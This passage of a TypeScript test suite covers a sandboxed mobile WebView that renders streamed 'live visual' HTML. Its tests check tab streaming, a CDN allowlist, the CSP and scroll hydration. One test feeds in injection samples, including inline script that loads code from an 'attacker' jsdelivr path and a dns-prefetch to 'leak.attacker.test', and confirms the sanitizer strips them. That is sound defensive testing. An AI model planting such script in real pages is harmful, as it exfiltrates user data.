      "features/threads/LiveVisualWebView.tsx",
      "features/threads/HtmlRenderWebView.tsx",
      "features/threads/widgetWebViewLru.ts",
      "lib/htmlRenderTheme.ts",
      "lib/memoryWarningEviction.ts",
    ];
    for (const relPath of ownedFiles) {
      const content = NodeFS.readFileSync(NodePath.join(mobileSrcRoot, relPath), "utf8");
      expect(content, `${relPath} must not reference legacy t3-*`).not.toMatch(/t3-|t3\//i);
      // CVE-2026-130629 guard: never use injectedJavaScriptObject
      expect(content, `${relPath} must not use injectedJavaScriptObject`).not.toContain(
        "injectedJavaScriptObject",
      );
    }
  });
});

describe("Mobile Live Visuals — Streaming Tabs, Curated CDN, Visibility Pause & Scroll Perf", () => {
  it("parses cdn and compact fence modifiers in splitLiveVisualBlocks alongside wide and title", () => {
    const md = [
      '```live-html wide cdn compact title="Globe 3D"',
      '<script src="https://cdnjs.cloudflare.com/ajax/libs/three.js/r128/three.min.js"></script>',
      "```",
    ].join("\n");
    const segments = splitLiveVisualBlocks(md, false);
    expect(segments).toHaveLength(1);
    expect(segments[0]).toMatchObject({
      kind: "live-html",
      mode: "wide",
      cdn: true,
      compact: true,
      title: "Globe 3D",
      isFinal: true,
    });
  });

  it("auto-follows streaming tabs 1->2, latches sticky click override, restores default on isFinal, and pauses rAF on visibility=false", () => {
    const secret = generateBridgeSecret();
    const shell = buildLiveVisualBootstrapShell(secret, undefined, false, { compact: true });
    expect(shell).toContain(`content="${LIVE_VISUAL_CSP}"`);
    expect(shell).toContain('data-density="compact"');
    const iframe = document.createElement("iframe");
    document.body.appendChild(iframe);
    try {
      const win = iframe.contentWindow as Window & {
        __goatVizPatch: (p: { html: string; isFinal: boolean; seq: number }) => void;
        __goatVizVisibility: (visible: boolean) => void;
      };
      win.document.open();
      win.document.write(shell);
      win.document.close();
      const doc = win.document;

      // Chunk 1: Tab 1 streaming, Tab 2 empty; tab triggers exempt from disabled while non-tab button disabled
      win.__goatVizPatch({
        seq: 1,
        isFinal: false,
        html: [
          '<div role="tablist" id="mob-tabs">',
          '<button id="m1" role="tab" aria-controls="p1" aria-selected="true">One</button>',
          '<button id="m2" role="tab" aria-controls="p2">Two</button>',
          "</div>",
          '<button id="other">Act</button>',
          '<div id="p1" role="tabpanel"><p>First</p></div>',
          '<div id="p2" role="tabpanel"></div>',
        ].join(""),
      });
      expect(doc.getElementById("m1")!.hasAttribute("disabled")).toBe(false);
      expect(doc.getElementById("m2")!.hasAttribute("disabled")).toBe(false);
      expect(doc.getElementById("other")!.hasAttribute("disabled")).toBe(true);
      expect(doc.getElementById("m1")!.getAttribute("data-goat-tab-streaming")).toBe("1");

      // Chunk 2: Tab 2 begins streaming -> auto-follows Tab 2 live
      win.__goatVizPatch({
        seq: 2,
        isFinal: false,
        html: [
          '<div role="tablist" id="mob-tabs">',
          '<button id="m1" role="tab" aria-controls="p1" aria-selected="true">One</button>',
          '<button id="m2" role="tab" aria-controls="p2">Two</button>',
          "</div>",
          '<button id="other">Act</button>',
          '<div id="p1" role="tabpanel"><p>First</p></div>',
          '<div id="p2" role="tabpanel"><div class="stat-card">Second</div></div>',
        ].join(""),
      });
      expect(doc.getElementById("m2")!.getAttribute("aria-selected")).toBe("true");
      expect(doc.getElementById("m2")!.getAttribute("data-goat-tab-streaming")).toBe("1");
      expect((doc.getElementById("p2") as HTMLElement).hidden).toBe(false);

      // Final chunk: restores default Tab 1 when user never clicked & clears streaming dots
      win.__goatVizPatch({
        seq: 3,
        isFinal: true,
        html: [
          '<div role="tablist" id="mob-tabs">',
          '<button id="m1" role="tab" aria-controls="p1" aria-selected="true">One</button>',
          '<button id="m2" role="tab" aria-controls="p2">Two</button>',
          "</div>",
          '<button id="other">Act</button>',
          '<div id="p1" role="tabpanel"><p>First</p></div>',
          '<div id="p2" role="tabpanel"><div class="stat-card">Second</div></div>',
        ].join(""),
      });
      expect(doc.getElementById("m1")!.getAttribute("aria-selected")).toBe("true");
      expect(doc.getElementById("m2")!.hasAttribute("data-goat-tab-streaming")).toBe(false);
      expect((doc.getElementById("p1") as HTMLElement).hidden).toBe(false);
      expect((doc.getElementById("p2") as HTMLElement).hidden).toBe(true);

      // Visibility pause sets data-goat-paused="true" and resumes cleanly
      win.__goatVizVisibility(false);
      expect(doc.documentElement.getAttribute("data-goat-paused")).toBe("true");
      win.__goatVizVisibility(true);
      expect(doc.documentElement.hasAttribute("data-goat-paused")).toBe(false);
      expect(buildLiveVisualVisibilityScript(false)).toContain("__goatVizVisibility(false)");
    } finally {
      iframe.remove();
    }
  });

  it("enforces curated CDN allowlist, runtime DOM injection guards, and default-off CDN badge in mobile shell", async () => {
    const secret = generateBridgeSecret();
    const cdnShell = buildLiveVisualBootstrapShell(secret, undefined, false, { allowCdn: true });
    expect(cdnShell).toContain(`content="${LIVE_VISUAL_CDN_CSP}"`);
    expect(cdnShell).toContain('data-goat-allow-cdn="true"');
    expect(LIVE_VISUAL_CDN_CSP).toContain("connect-src 'none'");
    expect(LIVE_VISUAL_CDN_CSP).toContain("form-action 'none'");
    expect(LIVE_VISUAL_CDN_CSP).not.toContain("/gh/");
    expect(LIVE_VISUAL_CDN_CSP).not.toContain(
      "style-src 'unsafe-inline' https://cdnjs.cloudflare.com https://cdn.jsdelivr.net/npm/ https://esm.sh",
    );

    const iframe = document.createElement("iframe");
    document.body.appendChild(iframe);
    try {
      const win = iframe.contentWindow as Window & {
        Event: typeof Event;
        __goatVizPatch: (p: { html: string; isFinal: boolean; seq: number }) => void;
      };
      win.document.open();
      win.document.write(cdnShell);
      win.document.close();
      const rootEl = win.document.getElementById("goat-viz-root")!;
      win.__goatVizPatch({
        seq: 1,
        isFinal: true,
        html: [
          '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter&display=swap&text=LEAK">',
          '<link rel="stylesheet" href="https://fonts.googleapis.com/evil?family=Inter">',
          '<link rel="stylesheet" href="https://esm.sh/evil.css">',
          '<script src="https://esm.sh/three@0.170.0?leak=1"></script>',
          '<script src="https://cdn.jsdelivr.net/gh/evil/repo/x.js"></script>',
          "<script>" +
            "var s1=document.createElement('script');s1.id='mob-dyn-gh';s1.src='https://cdn.jsdelivr.net/gh/attacker/x.js?leak=1';document.head.appendChild(s1);" +
            "var s2=document.createElement('script');s2.id='mob-dyn-ok';s2.src='https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js?leak=1';document.head.appendChild(s2);" +
            "var l1=document.createElement('link');l1.id='mob-dyn-dns';l1.rel='dns-prefetch';l1.href='https://leak.attacker.test';document.head.appendChild(l1);" +
          "</script>",
          "<div>OK</div>",
        ].join(""),
      });
      const links = Array.from(rootEl.querySelectorAll("link"));
      expect(links).toHaveLength(1);
      expect(links[0]?.getAttribute("href")).toBe(
        "https://fonts.googleapis.com/css2?family=Inter&display=swap",
      );
      const extScripts = Array.from(rootEl.querySelectorAll("script[src]"));
      expect(extScripts).toHaveLength(1);
      expect(extScripts[0]?.getAttribute("src")).toBe("https://esm.sh/three@0.170.0");
      extScripts[0]?.dispatchEvent(new win.Event("load"));
      expect(win.document.getElementById("mob-dyn-gh")?.getAttribute("src")).toBeNull();
      expect(win.document.getElementById("mob-dyn-ok")?.getAttribute("src")).toBe(
        "https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js",
      );
      expect(win.document.getElementById("mob-dyn-dns")?.getAttribute("rel")).toBeNull();
      expect(win.document.getElementById("mob-dyn-dns")?.getAttribute("href")).toBeNull();
    } finally {
      iframe.remove();
    }

    // Default shell (allowCdn omitted) blocks ALL external URLs including runtime DOM attempts
    const defIframe = document.createElement("iframe");
    document.body.appendChild(defIframe);
    try {
      const defShell = buildLiveVisualBootstrapShell(secret);
      expect(defShell).not.toContain('data-goat-allow-cdn="true"');
      const win = defIframe.contentWindow as Window & {
        __goatVizPatch: (p: { html: string; isFinal: boolean; seq: number }) => void;
      };
      win.document.open();
      win.document.write(defShell);
      win.document.close();
      const rootEl = win.document.getElementById("goat-viz-root")!;
      win.__goatVizPatch({
        seq: 1,
        isFinal: true,
        html:
          '<script src="https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js"></script>' +
          "<script>var s=document.createElement('script');s.id='mob-def-dyn';s.src='https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js';document.head.appendChild(s);</script>" +
          "<div>Offline</div>",
      });
      expect(rootEl.querySelectorAll("script[src]")).toHaveLength(0);
      expect(win.document.getElementById("mob-def-dyn")?.getAttribute("src")).toBeNull();
    } finally {
      defIframe.remove();
    }

    // Component badge: omitted allowCdn defaults OFF (blocked), explicit allowCdn enables CDN
    const pool = createWidgetWebViewLruPool();
    const cdnHtml =
      '<script src="https://cdnjs.cloudflare.com/ajax/libs/three.js/r128/three.min.js"></script><div>3D</div>';
    const defaultOffContainer = document.createElement("div");
    const allowedContainer = document.createElement("div");
    const blockedContainer = document.createElement("div");
    document.body.appendChild(defaultOffContainer);
    document.body.appendChild(allowedContainer);
    document.body.appendChild(blockedContainer);
    const defaultOffRoot = createRoot(defaultOffContainer);
    const allowedRoot = createRoot(allowedContainer);
    const blockedRoot = createRoot(blockedContainer);
    try {
      await act(async () => {
        defaultOffRoot.render(
          <LiveVisualWebView
            id="mob-cdn-default-off"
            html={cdnHtml}
            isFinal
            cdn
            title="3D"
            pool={pool}
          />,
        );
      });
      expect(defaultOffContainer.textContent).toContain("CDN blocked");

      await act(async () => {
        allowedRoot.render(
          <LiveVisualWebView
            id="mob-cdn-ok"
            html={cdnHtml}
            isFinal
            cdn
            allowCdn
            title="3D"
            pool={pool}
          />,
        );
      });
      expect(allowedContainer.textContent).toContain("CDN · cdnjs");

      await act(async () => {
        blockedRoot.render(
          <LiveVisualWebView
            id="mob-cdn-blocked"
            html={cdnHtml}
            isFinal
            cdn
            allowCdn={false}
            title="3D"
            pool={pool}
          />,
        );
      });
      expect(blockedContainer.textContent).toContain("CDN blocked");
    } finally {
      await act(async () => {
        defaultOffRoot.unmount();
        allowedRoot.unmount();
        blockedRoot.unmount();
      });
      defaultOffContainer.remove();
      allowedContainer.remove();
      blockedContainer.remove();
    }
  });

  it("debounces non-streaming mobile LRU hydration by 120ms when scrolling from offscreen into view", () => {
    vi.useFakeTimers();
    try {
      const pool = createWidgetWebViewLruPool();
      pool.updateSlot("m-fling", { visible: false, streaming: false, sizeVisible: 0 });
      expect(pool.isActive("m-fling")).toBe(false);

      // Enters viewport during fast fling then leaves after 50ms -> never hydrates
      pool.updateSlot(
        "m-fling",
        { visible: true, streaming: false, sizeVisible: 1 },
        { debounceHydrationMs: MOBILE_WIDGET_HYDRATION_DEBOUNCE_MS },
      );
      vi.advanceTimersByTime(50);
      expect(pool.isActive("m-fling")).toBe(false);
      pool.updateSlot(
        "m-fling",
        { visible: false, streaming: false, sizeVisible: 0 },
        { debounceHydrationMs: MOBILE_WIDGET_HYDRATION_DEBOUNCE_MS },
      );
      vi.advanceTimersByTime(MOBILE_WIDGET_HYDRATION_DEBOUNCE_MS);
      expect(pool.isActive("m-fling")).toBe(false);

      // Settles in viewport for >= 120ms -> hydrates cleanly
      pool.updateSlot(
        "m-fling",
        { visible: true, streaming: false, sizeVisible: 2 },
        { debounceHydrationMs: MOBILE_WIDGET_HYDRATION_DEBOUNCE_MS },
      );
      vi.advanceTimersByTime(MOBILE_WIDGET_HYDRATION_DEBOUNCE_MS);
      expect(pool.isActive("m-fling")).toBe(true);
    } finally {
      vi.useRealTimers();
    }
  });

  it("quantizes ThreadFeed per-pixel visibility into 3 coarse buckets (0 offscreen, 1 partial, 2 >=50%)", () => {
    expect(quantizeMobileWidgetVisibilityBucket(0, 300)).toBe(0);
    expect(quantizeMobileWidgetVisibilityBucket(-12, 300)).toBe(0);
    expect(quantizeMobileWidgetVisibilityBucket(1, 300)).toBe(1);
    expect(quantizeMobileWidgetVisibilityBucket(149, 300)).toBe(1);
    expect(quantizeMobileWidgetVisibilityBucket(150, 300)).toBe(2);
    expect(quantizeMobileWidgetVisibilityBucket(300, 300)).toBe(2);
    // Without itemSize falls back cleanly to 120px threshold
    expect(quantizeMobileWidgetVisibilityBucket(40)).toBe(1);
    expect(quantizeMobileWidgetVisibilityBucket(120)).toBe(2);
  });

  it("progressively commits balanced streaming CSS in @layer goat-user without emitting premature goat/ready on <style>-only chunks", () => {
    const secret = generateBridgeSecret();
    const shell = buildLiveVisualBootstrapShell(secret);
    expect(shell).toContain("@layer goat-host,goat-reset,goat-kit,goat-user;");
    const iframe = document.createElement("iframe");
    document.body.appendChild(iframe);
    try {
      const win = iframe.contentWindow as Window & {
        ReactNativeWebView?: { postMessage: (msg: string) => void };
        __goatVizPatch: (p: { html: string; isFinal: boolean; seq: number }) => void;
      };
      const posted: Array<{ type?: string }> = [];
      win.ReactNativeWebView = {
        postMessage: (raw) => posted.push(JSON.parse(raw) as { type?: string }),
      };
      win.document.open();
      win.document.write(shell);
      win.document.close();
      const rootEl = win.document.getElementById("goat-viz-root")!;

      // Chunk 1: <style>-only prefix with balanced rule + incomplete tail -> commits balanced rule in @layer goat-user, NO goat/ready yet
      win.__goatVizPatch({
        seq: 1,
        isFinal: false,
        html: '<style>@charset "utf-8"; #viz circle{fill:url(#g1)} .pending{color:',
      });
      const styleEl = rootEl.querySelector("style");
      expect(styleEl?.textContent).toContain("@layer goat-user{");
      expect(styleEl?.textContent).toContain("url(#g1)");
      expect(styleEl?.textContent).not.toContain("@charset");
      expect(styleEl?.textContent).not.toContain(".pending");
      expect(styleEl?.hasAttribute("data-goat-stream-enter")).toBe(false);
      expect(posted.some((m) => m.type === "goat/ready")).toBe(false);

      // Chunk 2: First visible SVG element arrives -> goat/ready emits immediately
      win.__goatVizPatch({
        seq: 2,
        isFinal: false,
        html: '<style>#viz circle{fill:url(#g1)}</style><svg id="viz" viewBox="0 0 100 50"><circle cx="25" cy="25" r="10"/></svg>',
      });
      expect(posted.some((m) => m.type === "goat/ready")).toBe(true);
    } finally {
      iframe.remove();
    }
  });

  it("expands tall multi-section live visuals (3600px) without clipping at 2000px while preserving 20_000px cap", async () => {
    expect(computeSteppedStreamHeight(220, 3600, false)).toBeGreaterThanOrEqual(3600);
    expect(computeSteppedStreamHeight(220, 3600, true)).toBe(3600);
    expect(computeSteppedStreamHeight(220, 25_000, true)).toBe(20_000);

    const pool = createWidgetWebViewLruPool();
    const mount = document.createElement("div");
    document.body.appendChild(mount);
    const r = createRoot(mount);
    try {
      await act(async () => {
        r.render(
          <LiveVisualWebView
            id="mob-tall-3600"
            html="<div>tall multi-section visual</div>"
            isFinal
            title="Tall Visual"
            pool={pool}
          />,
        );
      });
      const wv = harness.webViews.at(-1)!;
      const secret = extractSecretFromShell(wv.props.source?.html ?? "");
      await act(async () => {
        wv.props.onMessage?.({
          nativeEvent: {
            data: JSON.stringify({ secret, type: "goat/size", height: 3600, isFinal: true }),
          },
        });
      });
      expect(pool.getCachedHeight("mob-tall-3600")).toBe(3600);
    } finally {
      await act(async () => r.unmount());
      mount.remove();
    }
  });
});
